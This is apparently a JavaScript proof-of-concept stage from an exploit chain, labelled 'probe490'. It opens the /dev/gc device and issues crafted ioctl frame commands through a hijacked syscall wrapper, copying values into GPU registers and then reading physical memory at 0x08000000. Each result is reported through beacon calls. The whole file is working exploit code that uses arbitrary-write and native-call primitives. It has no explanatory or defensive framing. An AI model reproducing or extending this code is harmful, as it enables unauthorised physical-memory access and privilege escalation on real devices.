// probe490 — context-1 identity via the FRAME path (no user IB).
// F1 write 0x00180701 to scratch; F2 COPY scratch -> reg 0x2840.
// F3 write 0x00080000 to scratch; F4 COPY scratch -> reg 0x2854.
// F5 COPY src_sel=2 from physical 0x08000000 -> 0x226e. R6 READ.
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
const SCR_LO = 0x00145000, SCR_HI = 0x000000f8; // 0xf800145000 (writable)
const PHY_LO = 0x08000000, PHY_HI = 0x00000000;
let P = 0, F = 0, C = 0, ro = 0, fd = -1, val = -1;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function wrframe(value, lo, hi) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0xc0001000); write32(F + 0x3c, 0);
  write32(F + 0x04, 0xc0033700); write32(F + 0x08, 0x00000200);
  write32(F + 0x0c, lo); write32(F + 0x10, hi); write32(F + 0x14, value);
  write32(F + 0x18, 0xc0001000); write32(F + 0x1c, 0);
}
function copyreg(lo, hi, dst) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000); write32(F + 0x0c, 0x00100002);
  write32(F + 0x10, lo); write32(F + 0x14, hi); write32(F + 0x18, dst);
  write32(F + 0x1c, 0);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.POC_ROUNDS = 9;
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function oracle() { return Number((u64(ro) >> 8n) & 0xffffffffn); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, ER];
  if (R === 1) { wrframe(0x00180701, SCR_LO, SCR_HI); return [FR('w1'), CL('x1'), ER]; }
  if (R === 2) { copyreg(SCR_LO, SCR_HI, 0x2840); return [FR('c1'), CL('y1'), ER]; }
  if (R === 3) { wrframe(0x00080000, SCR_LO, SCR_HI); return [FR('w2'), CL('x2'), ER]; }
  if (R === 4) { copyreg(SCR_LO, SCR_HI, 0x2854); return [FR('c2'), CL('y2'), ER]; }
  if (R === 5) { copyreg(PHY_LO, PHY_HI, 0x226e); return [FR('rd'), CL('yr'), ER]; }
  if (R === 6) return [RD('r'), ER];
  return [ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { fd = n(v[1]); beacon('P490O', `fd=${fd}`); return false; }
  if (R === 6) { val = oracle(); beacon('P490A', `phy=0x${val.toString(16)}`); return false; }
  if (R === 7) { beacon('P490', `phy=0x${val.toString(16)}|real=${val !== 0xff00000 ? 1 : 0}`); return false; }
  return false;
}
function poc_finish() {}
